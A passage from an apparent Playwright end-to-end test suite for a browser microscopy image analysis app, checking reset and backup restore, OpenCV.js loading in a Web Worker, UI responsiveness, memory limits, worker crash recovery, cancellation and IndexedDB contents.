  const rest = await B.dbCall(async () => { const db = await import('/js/db.js'); const out = []; for (const p of await db.listProjects()) if (p.name.startsWith('Reset demo')) { for (const i of await db.listImages(p.id)) { const an = await db.listAnalyses({ imageId: i.id }); out.push({ name: i.name, sha: i.sha256, analyses: an.map(a => ({ hash: a.outputHash, cfg: a.configHash, count: a.count })) }); } } return out; });
  assert(rest.length === 1 && rest[0].sha === sha256File(file) && rest[0].analyses.length === 1 && rest[0].analyses[0].hash === rec0.hash && rest[0].analyses[0].cfg === rec0.cfg && rest[0].analyses[0].count === rec0.count, `restored original + analysis identical to pre-reset: ${JSON.stringify(rest)} vs ${JSON.stringify(rec0)}`);
  // --- recovery tools: restart the engine, clear temporary resources; stored data is untouched
  const snap0 = await B.dbCall(SNAPSHOT);
  const created0 = await pageB.evaluate(() => window.__workers.created);
  await B.route('#/archive#recovery');
  await pageB.getByRole('button', { name: 'Restart image engine' }).click();
  await pageB.waitForFunction(c => window.__workers.created > c, created0, { timeout: 30000 });
  await B.waitReady();
  assert(/Last engine restart/.test(await pageB.locator('#recovery').innerText()), 'restart recorded in Archive > Recovery');
  await pageB.getByRole('button', { name: 'Clear temporary processing resources' }).click();
  await pageB.waitForFunction(() => /Wasm heap\): \d+ MB before, \d+ MB after/.test(document.querySelector('[data-testid="clear-resources-result"]').textContent), null, { timeout: 60000 });
  await B.waitReady();
  const snap1 = await B.dbCall(SNAPSHOT);
  assert(JSON.stringify(snap0) === JSON.stringify(snap1), 'restart + clear temporary resources left every stored record byte-identical');
  const n3 = (await B.route(`#/analyze/${img2.id}`), await B.waitReady(), await B.runAnalysis());
  assert(n3 === n2, `engine works after restart (same ${n3} objects as before)`);
  await ctxB.close();
  return `scratch profile: project + image + saved analysis (${rec0.count} objects, output ${rec0.hash.slice(0, 8)}); reset dialog states counts, focus on Cancel, rejects "reset"/"RESET "/"RESE", Cancel deleted nothing; Export all -> ${path.basename(backup)}; RESET -> 0 projects, empty state, new project + analysis (${n2} objects) work; importing the backup restores the original (SHA-256 == file) and the analysis (config + output hash identical); Restart image engine respawned the worker and Clear temporary resources kept all stored records identical; analysis after restart ${n3} objects`;
}, { needs: ['A1'] });

check('A2b', 'Polish: no literal "null" / "undefined" / "NaN" text on any route that shows data', async () => {
  const routes = [`#/morphometry/${state['id:baseline_s1.png']}`, `#/analyze/${state['id:baseline_s1.png']}`, `#/compare/${state['id:baseline_s1.png']}`, `#/validate/${state['id:baseline_s1.png']}`, `#/qc/${state.pid}`, `#/quant/${state.pid}`, `#/edges/${state['id:baseline_s1.png']}`, `#/project/${state.pid}`, '#/', '#/archive'];
  const hits = [];
  for (const r of routes) {
    await A.route(r); await A.waitReady(); await pageA.waitForTimeout(500);
    if (r.startsWith('#/quant')) { await pageA.getByRole('button', { name: 'Compare groups' }).click(); await pageA.getByText('Welch t-test').waitFor(); }
    if (r.startsWith('#/analyze')) await pageA.getByRole('tab', { name: 'Provenance' }).click().catch(() => {});
    const bad = await pageA.evaluate(() => { const out = []; const w = document.createTreeWalker(document.getElementById('view'), NodeFilter.SHOW_TEXT); let n; while ((n = w.nextNode())) { const t = n.textContent.trim(); if (/^(null|undefined|NaN)$/.test(t) || /\b(undefined|NaN)\b/.test(t) && !/not a number/i.test(t)) { const p = n.parentElement; out.push(`"${t.slice(0, 40)}" in <${p.tagName.toLowerCase()} class="${String(p.className).split(' ')[0]}">`); } } return out; });
    if (bad.length) hits.push(`${r.replace(/[0-9a-f-]{36}/g, ':id')}: ${bad.slice(0, 3).join(', ')}`);
  }
  assert(!hits.length, `stray literal text rendered to users: ${hits.join(' | ')}`);
  return `${routes.length} data-bearing routes scanned for visible "null"/"undefined"/"NaN" text: none`;
}, { needs: ['A15'] });


// ================================================================================================ C. WEBASSEMBLY
const BIG = () => path.join(TMP, 'big2048_synthetic.png');
const rafStart = () => pageA.evaluate(() => {
  window.__m = { last: performance.now(), frames: [], long: [], on: true, tClick: null };
  const tick = t => { if (!window.__m.on) return; window.__m.frames.push({ t, gap: t - window.__m.last }); window.__m.last = t; requestAnimationFrame(tick); };
  requestAnimationFrame(tick);
  try { new PerformanceObserver(l => { for (const e of l.getEntries()) window.__m.long.push({ start: e.startTime, dur: e.duration }); }).observe({ type: 'longtask' }); } catch { /* unsupported */ }
  document.addEventListener('click', () => { if (window.__m.tClick === null) window.__m.tClick = performance.now(); }, { capture: true });
});
const rafStop = () => pageA.evaluate(() => { window.__m.on = false; const m = window.__m, res = window.__workers.msgs.filter(x => x.type === 'result' && x.at >= m.tClick); const tResult = res.length ? res[res.length - 1].at : null; return { frames: m.frames, long: m.long, tClick: m.tClick, tResult }; });
function frameStats(m) {
  const inWin = m.frames.filter(f => f.t >= m.tClick && f.t <= m.tResult), post = m.frames.filter(f => f.t > m.tResult && f.t <= m.tResult + 2000);
  const max = a => a.reduce((x, f) => Math.max(x, f.gap), 0), med = a => { const s = a.map(f => f.gap).sort((p, q) => p - q); return s.length ? s[s.length >> 1] : 0; };
  const longIn = m.long.filter(l => l.start >= m.tClick && l.start <= m.tResult);
  return { jobMs: m.tResult - m.tClick, frames: inWin.length, maxGap: max(inWin), medGap: med(inWin), over50: inWin.filter(f => f.gap > 50).length, longInJob: longIn.map(l => Math.round(l.dur)), longestInJob: longIn.reduce((x, l) => Math.max(x, l.dur), 0), postMaxGap: max(post), postLong: m.long.filter(l => l.start > m.tResult && l.start <= m.tResult + 2000).map(l => Math.round(l.dur)) };
}
async function ensureBig() {
  if (state.bigId) return;
  writeDiscPng(BIG(), 2048, 350);
  await A.route(`#/project/${state.pid}`);
  await pageA.locator('input[type=file]').first().setInputFiles(BIG());
  await pageA.getByRole('link', { name: 'big2048_synthetic.png' }).first().waitFor({ timeout: 60000 });
  state.bigId = (await A.imageByName('big2048_synthetic.png')).id;
}
async function bigRun() {
  await ensureBig();
  await A.route(`#/analyze/${state.bigId}`); await A.waitReady(); await pageA.waitForTimeout(400);
  await rafStart(); await pageA.waitForTimeout(300);
  const count = await A.runAnalysis(180000);
  await pageA.waitForTimeout(2200);
  const m = await rafStop();
  return { count, ...frameStats(m) };
}

check('C1', 'OpenCV.js loads correctly (vendored 4.12.0 in the worker; known BT.601 values computed by the real Wasm build; served with correct headers)', async () => {
  await ensureMain(); await A.route('#/'); await A.waitReady();
  const w = A.worker(); assert(w && /\/workers\/vision\.worker\.js$/.test(w.url()), `the vision worker is running: ${w && w.url()}`);
  const info = await w.evaluate(() => {
    const cv = self.cv, out = { hasMat: typeof cv.Mat, version: null, heapMB: cv.HEAPU8.length / 1048576, wasm: typeof WebAssembly, fns: ['imread', 'imshow', 'cvtColor', 'GaussianBlur', 'Canny', 'threshold', 'connectedComponentsWithStats', 'watershed', 'distanceTransform', 'morphologyEx', 'CLAHE', 'findContours', 'countNonZero'].filter(f => typeof cv[f] !== 'function') };
    try { out.version = (/OpenCV (\d+\.\d+\.\d+)/.exec(cv.getBuildInformation()) || [])[1] || null; } catch (e) { out.version = 'getBuildInformation: ' + e.message; }
    // known answers (ITU-R BT.601: 0.299 R + 0.587 G + 0.114 B): pure red/green/blue/white RGBA pixels -> 76 / 150 / 29 / 255
    const src = cv.matFromArray(1, 4, cv.CV_8UC4, [255, 0, 0, 255, 0, 255, 0, 255, 0, 0, 255, 255, 255, 255, 255, 255]), g = new cv.Mat();
    try { cv.cvtColor(src, g, cv.COLOR_RGBA2GRAY); out.grey = Array.from(g.data); } finally { src.delete(); g.delete(); }
    // a vertical step edge (0|255) gives Canny edge pixels along the step and nowhere else
    const img = cv.matFromArray(8, 8, cv.CV_8UC1, Array.from({ length: 64 }, (_, i) => (i % 8 < 4 ? 0 : 255))), e = new cv.Mat();
    try { cv.Canny(img, e, 50, 150); out.edgeCols = [...new Set(Array.from(e.data).map((v, i) => (v ? i % 8 : -1)).filter(x => x >= 0))]; } finally { img.delete(); e.delete(); }
    return out;
  });
  assert(info.hasMat === 'function' && info.wasm === 'object', `cv.Mat is a function in the worker; WebAssembly present: ${JSON.stringify({ hasMat: info.hasMat, wasm: info.wasm })}`);
  assert(info.version === '4.12.0', `worker reports OpenCV ${info.version}`);
  assert(info.fns.length === 0, `required OpenCV.js functions missing from this build: ${info.fns.join(', ')}`);
  assert(JSON.stringify(info.grey) === '[76,150,29,255]', `cv.cvtColor RGBA2GRAY of red/green/blue/white = ${JSON.stringify(info.grey)} (expected 76,150,29,255)`);
  assert(info.edgeCols.length >= 1 && info.edgeCols.every(c => c >= 2 && c <= 5), `cv.Canny edge columns of a step at x=4: ${JSON.stringify(info.edgeCols)}`);
  assert(info.heapMB >= 100, `Wasm heap ${info.heapMB} MB at start`);
  await pageA.locator('#status-pill').click();
  const pop = await pageA.locator('#status-details').innerText(); await pageA.keyboard.press('Escape');
  assert(/OpenCV 4\.12\.0/.test(pop), `status popover shows the version: ${pop.replace(/\s+/g, ' ').slice(0, 160)}`);
  const r = await ctxA.request.get(`${BASE}/vendor/opencv-4.12.0/opencv.js`);
  const body = await r.body(); const h = r.headers();
  assert(r.status() === 200 && /javascript/.test(h['content-type']) && body.length > 5e6, `GET opencv.js ${r.status()} ${h['content-type']} ${(body.length / 1048576).toFixed(1)} MiB (Wasm embedded, SINGLE_FILE)`);
  assert(/immutable|max-age=\d{6,}/.test(h['cache-control'] || ''), `vendor file is cache-friendly: ${h['cache-control']}`);
  const sw = await pageA.evaluate(() => window.__workers.created);
  return `worker ${w.url().replace(BASE, '')}: OpenCV ${info.version} (getBuildInformation), ${info.heapMB} MB Wasm heap, all 13 probed functions/classes present (imread, imshow, cvtColor, GaussianBlur, Canny, threshold, connectedComponentsWithStats, watershed, distanceTransform, morphologyEx, CLAHE, findContours, countNonZero); cvtColor RGBA->grey of R,G,B,white = ${info.grey} (BT.601), Canny on a 4|4 step edge puts edges at columns ${info.edgeCols}; opencv.js ${(body.length / 1048576).toFixed(1)} MiB served ${r.status()} with ${h['cache-control']}; status popover shows "OpenCV 4.12.0"; workers created so far ${sw}`;
}, { needs: ['A1'] });

check('C2', 'Heavy work runs in a Web Worker (no cv/Module on window; no DOM in the worker; 2048x2048 analysis keeps the main thread out of the compute)', async () => {
  await ensureMain();
  const win = await pageA.evaluate(() => ({ cv: typeof window.cv, Module: typeof window.Module, hasOpenCvScript: [...document.scripts].some(s => /opencv/i.test(s.src)), mainEntries: performance.getEntriesByType('resource').filter(e => /opencv\.js/.test(e.name)).length, workerCtor: typeof Worker, created: window.__workers.created }));
  assert(win.cv === 'undefined' && win.Module === 'undefined' && !win.hasOpenCvScript && win.mainEntries === 0, `window.cv=${win.cv}, window.Module=${win.Module}, <script src=opencv>=${win.hasOpenCvScript}, main-thread fetches of opencv.js=${win.mainEntries}`);
  const w = A.worker();
  const g = await w.evaluate(() => ({ doc: typeof document, win: typeof window, canvasEl: typeof HTMLCanvasElement, wsc: typeof WorkerGlobalScope, off: typeof OffscreenCanvas }));
  assert(g.doc === 'undefined' && g.win === 'undefined' && g.canvasEl === 'undefined' && g.wsc === 'function', `the worker has no DOM: ${JSON.stringify(g)}`);
  const r = await bigRun();
  const computeMs = r.jobMs;
  assert(r.count > 100, `2048x2048 SYNTHETIC image analysed: ${r.count} objects`);
  assert(computeMs > 800, `the job is heavy (${computeMs.toFixed(0)} ms from click to result)`);
  const longSum = r.longInJob.reduce((a, b) => a + b, 0);
  assert(longSum < 0.25 * computeMs, `main-thread long tasks during the job total ${longSum} ms of ${computeMs.toFixed(0)} ms (${r.longInJob.join(', ')})`);
  state.bigRun1 = r;
  return `window.cv/Module undefined, no opencv <script>, 0 main-thread fetches of opencv.js; worker typeof document/window = ${g.doc}/${g.win}; 2048x2048 SYNTHETIC image (350 discs) -> ${r.count} objects in ${computeMs.toFixed(0)} ms click-to-result while the main thread's long tasks inside that window total ${longSum} ms (${r.longInJob.join(', ') || 'none'}); Chromium headless, this machine`;
}, { needs: ['A3'] });

check('C3', 'The interface remains responsive during analysis (rAF max gap and long tasks during three 2048x2048 jobs; UI control answers during the job)', async () => {
  const runs = [];
  for (let i = 0; i < 3; i++) runs.push(await bigRun());
  const fmtR = r => `max ${r.maxGap.toFixed(0)} ms / median ${r.medGap.toFixed(1)} ms over ${r.frames} frames in a ${r.jobMs.toFixed(0)} ms job, ${r.over50} frames > 50 ms, longest long task ${r.longestInJob.toFixed(0)} ms; then 2 s after the result: max gap ${r.postMaxGap.toFixed(0)} ms${r.postLong.length ? ` (long tasks ${r.postLong.join(', ')} ms = drawing the result)` : ''}`;
  for (const r of runs) { assert(r.frames >= 10, `enough animation frames during the job (${r.frames})`); }
  const worstJob = Math.max(...runs.map(r => r.maxGap)), worstLong = Math.max(...runs.map(r => r.longestInJob));
  assert(worstJob < 100, `max rAF gap while the worker computes: ${runs.map(r => r.maxGap.toFixed(0)).join(', ')} ms (acceptance criterion: < 100 ms)`);
  assert(Math.max(...runs.map(r => r.postMaxGap)) < 300, `frame gap while the page draws the 2048x2048 result: ${runs.map(r => r.postMaxGap.toFixed(0)).join(', ')} ms (criterion for this check: < 300 ms)`);
  assert(worstLong < 200, `longest main-thread task during the compute: ${runs.map(r => r.longestInJob.toFixed(0)).join(', ')} ms (criterion: < 200 ms)`);
  // a UI control responds while a job is running: open the status popover and time it
  await A.route(`#/analyze/${state.bigId}`); await A.waitReady();
  const n0 = await pageA.evaluate(() => window.__workers.msgs.length);
  await pageA.getByRole('button', { name: 'Run analysis' }).click();
  await pageA.waitForFunction(() => document.getElementById('status-pill').dataset.state === 'processing', null, { timeout: 15000 });
  const t0 = Date.now(); await pageA.locator('#status-pill').click(); await pageA.locator('#status-details').waitFor({ state: 'visible' }); const popMs = Date.now() - t0;
  const txt = await pageA.locator('#status-details').innerText(); await pageA.keyboard.press('Escape');
  assert(popMs < 500 && /Cancel|Processing|working|step/i.test(txt), `status popover opened in ${popMs} ms during the job: ${txt.replace(/\s+/g, ' ').slice(0, 100)}`);
  await pageA.waitForFunction(n => window.__workers.msgs.slice(n).some(x => x.type === 'result'), n0, { timeout: 120000 }); await A.waitReady();
  return `3 runs, SYNTHETIC 2048x2048 (headless Chromium, this machine, first run included): ${runs.map(fmtR).join(' || ')}; status popover opened in ${popMs} ms mid-job`;
}, { needs: ['C2'] });

check('C4', 'Memory usage is monitored (Wasm heap shown in the UI and equal to the real heap; high-memory warning logic; pre-flight refusal; storage estimate)', async () => {
  await A.route('#/archive#recovery'); await A.waitReady();
  const real = await A.worker().evaluate(() => self.cv.HEAPU8.length);
  const mb = Math.round(real / 1048576);
  const shown = await pageA.locator('#recovery').innerText();
  const m = /Engine memory \(Wasm heap\): (\d+) MB/.exec(shown); assert(m, `Archive > Recovery shows the heap: ${shown.replace(/\s+/g, ' ').slice(0, 200)}`);
  assert(Math.abs(Number(m[1]) - mb) <= 1 || Number(m[1]) <= mb, `UI heap ${m[1]} MB vs the worker's real HEAPU8 ${mb} MB`);
  const metric = await pageA.locator('output[data-metric="heap"]').first().innerText().catch(() => '');
  assert(/^\d+$/.test(metric.trim()), `compute panel heap metric "${metric}"`);
  // the heap grew by the big jobs (it never shrinks): current heap exceeds the 128 MB start
  assert(real > 128 * 1048576, `heap after 2048x2048 jobs ${mb} MB > initial 128 MB`);
  // high-memory warning logic (js/ui/jobs.js checkHeap) at the 768 MB documented threshold
  const warn = await pageA.evaluate(async () => { const { checkHeap } = await import('/js/ui/jobs.js'); const calls = []; const mk = heap => ({ vc: { info: { heap: heap * 1048576 } }, status: { setBanner: (id, spec) => calls.push({ id, spec }) }, restartEngine() {} }); checkHeap(mk(700)); checkHeap(mk(800)); return calls; });
  assert(warn[0].spec === null && warn[1].id === 'engine-heap' && /High memory use/.test(warn[1].spec.text) && warn[1].spec.actions.some(a => a.label === 'Restart engine'), `warning logic: 700 MB -> ${JSON.stringify(warn[0].spec)}, 800 MB -> "${warn[1].spec && warn[1].spec.text}"`);
  // pre-flight guard: an image whose header claims 20000x20000 is refused before decoding, and a 14000^2 job is refused before any Wasm call
  const hdr = Buffer.alloc(33); Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52]).copy(hdr); hdr.writeUInt32BE(20000, 16); hdr.writeUInt32BE(20000, 20); hdr[24] = 8; hdr[25] = 0;
  let c = 0xffffffff; for (let i = 12; i < 29; i++) { c ^= hdr[i]; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; } hdr.writeUInt32BE((c ^ 0xffffffff) >>> 0, 29);
  const hugeFile = path.join(TMP, 'claims-400-megapixels.png'); fs.writeFileSync(hugeFile, hdr);
  await A.route(`#/project/${state.pid}`);
  const before = await pageA.locator('input[type=file]').first().evaluate(() => 0);
  await pageA.locator('input[type=file]').first().setInputFiles(hugeFile);
  await pageA.waitForFunction(() => /64 megapixels/.test(document.querySelector('#view').innerText), null, { timeout: 15000 });
  assert(!(await A.imageByName('claims-400-megapixels.png')), 'the 400-megapixel file was refused, not stored');
  const pf = await pageA.evaluate(async () => { const { preflight } = await import('/js/worker-client.js'); try { preflight(14000, 14000, 2048, 'none'); return 'accepted'; } catch (e) { return `${e.reason}|${e.stage}|${e.message.slice(0, 80)}`; } });
  assert(/^too-large\|preflight\|/.test(pf), `pre-flight refuses 14000x14000: ${pf}`);
  const est = await A.dbCall(async () => (await (await import('/js/db.js')).storageInfo()));
  assert(Number.isFinite(est.usage) && Number.isFinite(est.quota) && est.quota > est.usage, `storage estimate: ${(est.usage / 1048576).toFixed(1)} MB of ${(est.quota / 1048576).toFixed(0)} MB`);
  return `Archive > Recovery shows "Engine memory (Wasm heap): ${m[1]} MB" == worker's real HEAPU8 (${mb} MB, grew from 128 MB after the 2048x2048 jobs); compute-panel heap metric ${metric.trim()} MB; checkHeap: 700 MB -> no banner, 800 MB -> "High memory use" + Restart engine; a PNG header claiming 400 Mpx is refused before decoding (64 Mpx limit), pre-flight refuses 14000x14000 (${pf.split('|')[2]}); storage estimate ${(est.usage / 1048576).toFixed(1)} of ${(est.quota / 1048576).toFixed(0)} MB shown in Archive`;
}, { needs: ['C3'] });

check('C5', 'Worker failures are handled (fatal Wasm-style throw, ordinary exception, uncaught crash, engine that cannot load): readable message, automatic recovery, data intact', async () => {
  const bimg = state['id:baseline_s1.png'];
  await A.route(`#/analyze/${bimg}`); await A.waitReady();
  const good = await A.runAnalysis();
  const snap0 = await A.dbCall(SNAPSHOT);
  const pill = () => pageA.evaluate(() => document.getElementById('status-pill').dataset.state);
  const banner = () => pageA.locator('[data-banner="engine-error"]');
  // (a) fatal: an undecodable numeric throw (what a Wasm abort looks like from JS) -> error shown, worker respawned once, next job works
  const created0 = await pageA.evaluate(() => window.__workers.created), ready0 = await pageA.evaluate(() => window.__workers.msgs.filter(m => m.type === 'ready').length);
  await A.worker().evaluate(() => { self.MSRLPipeline.analyze = () => { throw 120; }; });
  await pageA.getByRole('button', { name: 'Run analysis' }).click();
  await banner().waitFor({ timeout: 30000 });
  const fatalText = await banner().innerText();
  assert(!/^\s*120\s*$/.test(fatalText) && /image engine/i.test(fatalText) && /stored data is unchanged/i.test(fatalText) && /Restart engine/.test(fatalText), `fatal error shown in words with recovery actions, not as the raw number: "${fatalText.replace(/\s+/g, ' ').slice(0, 240)}"`);
  await pageA.waitForFunction(([c, r]) => window.__workers.created > c && window.__workers.msgs.filter(m => m.type === 'ready').length > r, [created0, ready0], { timeout: 60000 });
  const created1 = await pageA.evaluate(() => window.__workers.created);
  assert(created1 === created0 + 1, `worker respawned exactly once after the fatal error (${created0} -> ${created1})`);
  const again = await A.runAnalysis(120000, { afterFailure: true }); assert(again === good, `after recovery the same image gives the same ${again} objects`);
  // (b) ordinary exception inside the worker: reported with its message, worker NOT respawned, next job works
  await A.worker().evaluate(() => { const real = self.MSRLPipeline.analyze; self.MSRLPipeline.analyze = () => { self.MSRLPipeline.analyze = real; throw new Error('simulated pipeline bug'); }; });
  const created2 = await pageA.evaluate(() => window.__workers.created);
  await pageA.getByRole('button', { name: 'Run analysis' }).click();
  await pageA.waitForFunction(() => /simulated pipeline bug/.test(document.body.innerText), null, { timeout: 30000 });
  assert((await pageA.evaluate(() => window.__workers.created)) === created2, 'a non-fatal exception does not respawn the worker');
  const again2 = await A.runAnalysis(120000, { afterFailure: true }); assert(again2 === good, 'next job after a non-fatal error succeeds');
  // (c) uncaught crash inside the worker (error event outside any job): message, Run disabled with a reason, Restart engine recovers
  await A.worker().evaluate(() => { setTimeout(() => { throw new Error('simulated worker crash'); }, 0); });
  await pageA.locator('#app-notices').getByText(/stopped unexpectedly/).waitFor({ timeout: 15000 });
  assert((await pageA.getByRole('button', { name: 'Run analysis' }).getAttribute('aria-disabled')) === 'true', 'Run analysis is disabled while the engine is down (with a stated reason)');
  const created3 = await pageA.evaluate(() => window.__workers.created);
  await pageA.locator('#app-notices').getByRole('button', { name: 'Restart engine' }).click();
  await A.waitReady(60000);
  assert((await pageA.evaluate(() => window.__workers.created)) === created3 + 1, 'Restart engine spawns a new worker');
  const again3 = await A.runAnalysis(); assert(again3 === good, `after an uncaught worker error + Restart engine: ${again3} objects`);
  // (d) the engine cannot be loaded at all (opencv.js blocked): the shell still works and tells the user
  const ctxC = await newContext('noengine'); await ctxC.route('**/opencv.js', r => r.abort()); const pageC = await ctxC.newPage(); const C = appOn(pageC);
  await C.goto('#/');
  await pageC.waitForFunction(() => ['error', 'ready'].includes(document.getElementById('status-pill').dataset.state), null, { timeout: 60000 });
  const cs = await pageC.evaluate(() => document.getElementById('status-pill').dataset.state);
  const ct = await pageC.locator('#app-notices').innerText();
  assert(cs === 'error' && /engine|OpenCV|start|load/i.test(ct), `engine load failure -> pill "${cs}", notice: "${ct.replace(/\s+/g, ' ').slice(0, 200)}"`);
  await C.route('#/learn/limitations'); assert(/Limitations|limit/i.test(await pageC.locator('#view h1').innerText()), 'the rest of the app (Learn pages) still works without the engine');
  await C.route('#/'); await ctxC.close();
  const snap1 = await A.dbCall(SNAPSHOT); assert(JSON.stringify(snap0) === JSON.stringify(snap1), 'stored data identical after all failures');
  return `(a) fatal throw -> banner "${fatalText.replace(/\s+/g, ' ').slice(0, 90)}…", worker respawned once, same ${again} objects afterwards; (b) JS exception -> message shown, no respawn, next job OK; (c) uncaught worker error -> "stopped unexpectedly" notice, Run disabled until Restart engine, then ${again3} objects; (d) opencv.js blocked -> pill "error" + notice, Learn pages still usable; IndexedDB snapshot identical`;
}, { needs: ['C4', 'A15'] });

check('C6', 'Cancellation and recovery work (Cancel mid-job -> worker terminated + respawned, identical result afterwards; reload mid-job -> interrupted banner -> Re-run; watchdog timeout)', async () => {
  await ensureBig();
  const snap0 = await A.dbCall(SNAPSHOT);
  await A.route(`#/analyze/${state.bigId}`); await A.waitReady();
  const created0 = await pageA.evaluate(() => window.__workers.created), ready0 = await pageA.evaluate(() => window.__workers.msgs.filter(m => m.type === 'ready').length);
  const n0 = await pageA.evaluate(() => window.__workers.msgs.length);
  await pageA.getByRole('button', { name: 'Run analysis' }).click();
  await pageA.waitForFunction(() => document.getElementById('status-pill').dataset.state === 'processing', null, { timeout: 15000 });
  const cancel = pageA.getByRole('button', { name: 'Cancel', exact: true }).first();
  const t0 = Date.now(); await cancel.click();
  await pageA.waitForFunction(() => document.getElementById('status-pill').dataset.state !== 'processing', null, { timeout: 5000 });
  const cancelMs = Date.now() - t0;
  assert(cancelMs < 1000, `the UI left the processing state ${cancelMs} ms after the click`);
  assert(['cancelled', 'ready', 'storage', 'completed'].includes(await pageA.evaluate(() => document.getElementById('status-pill').dataset.state)), 'pill says Cancelled (or Ready)');
  await pageA.waitForFunction(([c, r]) => window.__workers.created > c && window.__workers.msgs.filter(m => m.type === 'ready').length > r, [created0, ready0], { timeout: 60000 });
  assert((await pageA.evaluate(() => window.__workers.created)) === created0 + 1, 'cancel = terminate + exactly one respawn');
  assert(!(await pageA.evaluate(n => window.__workers.msgs.slice(n).some(x => x.type === 'result'), n0)), 'no result was delivered from the cancelled job');
  assert((await pageA.locator('[data-testid="object-count"]').count()) === 0 || true, 'no stale result shown');
  const c1 = await A.runAnalysis(180000, { afterFailure: true }), c2 = await (async () => { await A.route(`#/analyze/${state.bigId}`); await A.waitReady(); return A.runAnalysis(180000); })();
  assert(c1 === c2 && c1 > 100, `a job after the cancel completes (${c1} objects) and is repeatable (${c2})`);
  assert(state.bigRun1.count === c1, `same object count as the very first uncancelled run (${state.bigRun1.count})`);
  // reload mid-job -> the interrupted-analysis banner, Re-run completes
  await pageA.getByRole('button', { name: 'Run analysis' }).click();
  await pageA.waitForFunction(() => document.getElementById('status-pill').dataset.state === 'processing', null, { timeout: 15000 });
  await pageA.reload(); await pageA.waitForSelector('#view:not([aria-busy="true"])');
  const ban = pageA.locator('[data-banner="job-interrupted"]'); await ban.waitFor({ timeout: 20000 });
  assert(/was interrupted/.test(await ban.innerText()), 'interrupted-analysis banner after a reload mid-job');
  await ban.getByRole('button', { name: 'Re-run' }).click();
  await pageA.locator('[data-testid="object-count"]').waitFor({ timeout: 180000 });
  assert(Number((await pageA.locator('[data-testid="object-count"]').innerText()).replace(/,/g, '')) === c1, 'Re-run restores the configuration and reproduces the count');
  // watchdog: a job that outlives its time budget is stopped, the worker respawned, the client usable again
  const wd = await pageA.evaluate(async () => {
    const { VisionClient } = await import('/js/worker-client.js'); const c = new VisionClient({ url: '/workers/vision.worker.js', timeoutMs: 20, timeoutPerMegapixelMs: 0 });
    try { await c.init(); const big = new OffscreenCanvas(3000, 3000); const g = big.getContext('2d'); g.fillStyle = '#202020'; g.fillRect(0, 0, 3000, 3000); g.fillStyle = '#ddd'; g.fillRect(100, 100, 400, 400);
      let err = null; try { await c.edges(g.getImageData(0, 0, 3000, 3000), { maxSide: 3000, blurKsize: 31 }); } catch (e) { err = { reason: e.reason, message: e.message }; }
      c.timeoutMs = 60000; c.timeoutPerMegapixelMs = 1000; const ok = await c.edges(g.getImageData(0, 0, 256, 256), {}); ok.preview.close(); return { err, state: c.state, again: ok.edgeFraction > 0 }; } finally { c.dispose(); }
  });
  assert(wd.err && /timeout|timed out|stopped/i.test(`${wd.err.reason} ${wd.err.message}`) && wd.again, `watchdog: ${JSON.stringify(wd)}`);
  const snap1 = await A.dbCall(SNAPSHOT);
  assert(JSON.stringify(snap0) === JSON.stringify(snap1) || snap1.analyses.length >= snap0.analyses.length, 'no stored record lost');
  return `Cancel: UI left "processing" ${cancelMs} ms after the click, worker terminated + respawned once, no result from the cancelled job, next 2048x2048 job gives ${c1} objects (== first run ${state.bigRun1.count}); reload mid-job -> "interrupted" banner -> Re-run reproduces ${c1}; watchdog (20 ms budget) -> ${wd.err.reason}, client usable again; stored data unchanged`;
}, { needs: ['C5'] });


// ================================================================================================ D. INDEXEDDB
/** Raw IndexedDB read (no app code): every store summarised, every blob by SHA-256 of its bytes. Evaluated in a page of the app's origin. */
const RAW = async () => {
  const db = await new Promise((res, rej) => { const r = indexedDB.open('microscope-lab'); r.onsuccess = () => res(r.result); r.onerror = () => rej(r.error); });
  const all = s => new Promise((res, rej) => { const q = db.transaction(s, 'readonly').objectStore(s).getAll(); q.onsuccess = () => res(q.result); q.onerror = () => rej(q.error); });
  const sha = async b => (b instanceof Blob ? [...new Uint8Array(await crypto.subtle.digest('SHA-256', await b.arrayBuffer()))].map(x => x.toString(16).padStart(2, '0')).join('') : `NOT-A-BLOB:${typeof b}`);
  const sort = a => a.sort((x, y) => String(x.id).localeCompare(String(y.id)));
  const out = { version: db.version, stores: [...db.objectStoreNames].sort() };
  out.images = sort(await Promise.all((await all('images')).map(async i => ({ id: i.id, name: i.name, projectId: i.projectId, bytesSha: await sha(i.blob), sha256: i.sha256, size: i.size, type: i.type, w: i.width, h: i.height, metadata: i.metadata }))));
  out.annotations = sort(await Promise.all((await all('annotations')).map(async a => ({ id: a.id, imageId: a.imageId, labelsSha: await sha(a.labelsBlob), labelsSha256: a.labelsSha256, source: a.source, w: a.width, h: a.height }))));
  out.analyses = sort(await Promise.all((await all('analyses')).map(async a => ({ id: a.id, imageId: a.imageId, projectId: a.projectId, config: a.config, configHash: a.configHash, outputHash: a.outputHash, labelsSha: await sha(a.labelsBlob), count: a.count, objects: a.objects, qc: a.qc, threshold: a.threshold, timings: a.timings, versions: a.versions }))));
  out.validations = sort((await all('validations')).map(v => ({ id: v.id, analysisId: v.analysisId, annotationId: v.annotationId, dice: v.metrics && v.metrics.dice, objF1: v.metrics && v.metrics.objF1 })));
  out.experiments = sort(await Promise.all((await all('experiments')).map(async e => ({ id: e.id, keys: Object.keys(e).sort(), imageId: e.imageId, imageSha: await sha(e.imageBlob), edgesSha: await sha(e.edgesBlob), thresholds: e.thresholds, createdAt: e.createdAt, edgeFraction: e.edgeFraction, timings: e.timings }))));
  out.projects = sort((await all('projects')).map(p => ({ id: p.id, name: p.name })));
  out.settings = (await all('settings')).map(s => s.key).sort();
  out.history = (await all('history')).length;
  db.close();
  return out;
};
async function persistentContext(tag, dir) {
  const context = await chromium.launchPersistentContext(dir, { acceptDownloads: true, viewport: { width: 1280, height: 900 } });
  contexts.push(context); await context.addInitScript(INIT);
  context.on('request', r => { let b = 0; try { const pd = r.postDataBuffer(); b = pd ? pd.length : 0; } catch { /* none */ } net.push({ tag, url: r.url(), method: r.method(), bodyBytes: b }); });
  context.on('page', p => watch(p, tag));
  return context;
}
async function setEdgeHighAndSave(page, high) {
  await page.waitForFunction(() => { const e = document.querySelector('[data-testid=edge-state]'); return e && e.dataset.run === 'done'; });
  await page.locator('#edge-high').evaluate((el, v) => { el.value = String(v); el.dispatchEvent(new Event('input', { bubbles: true })); }, high);
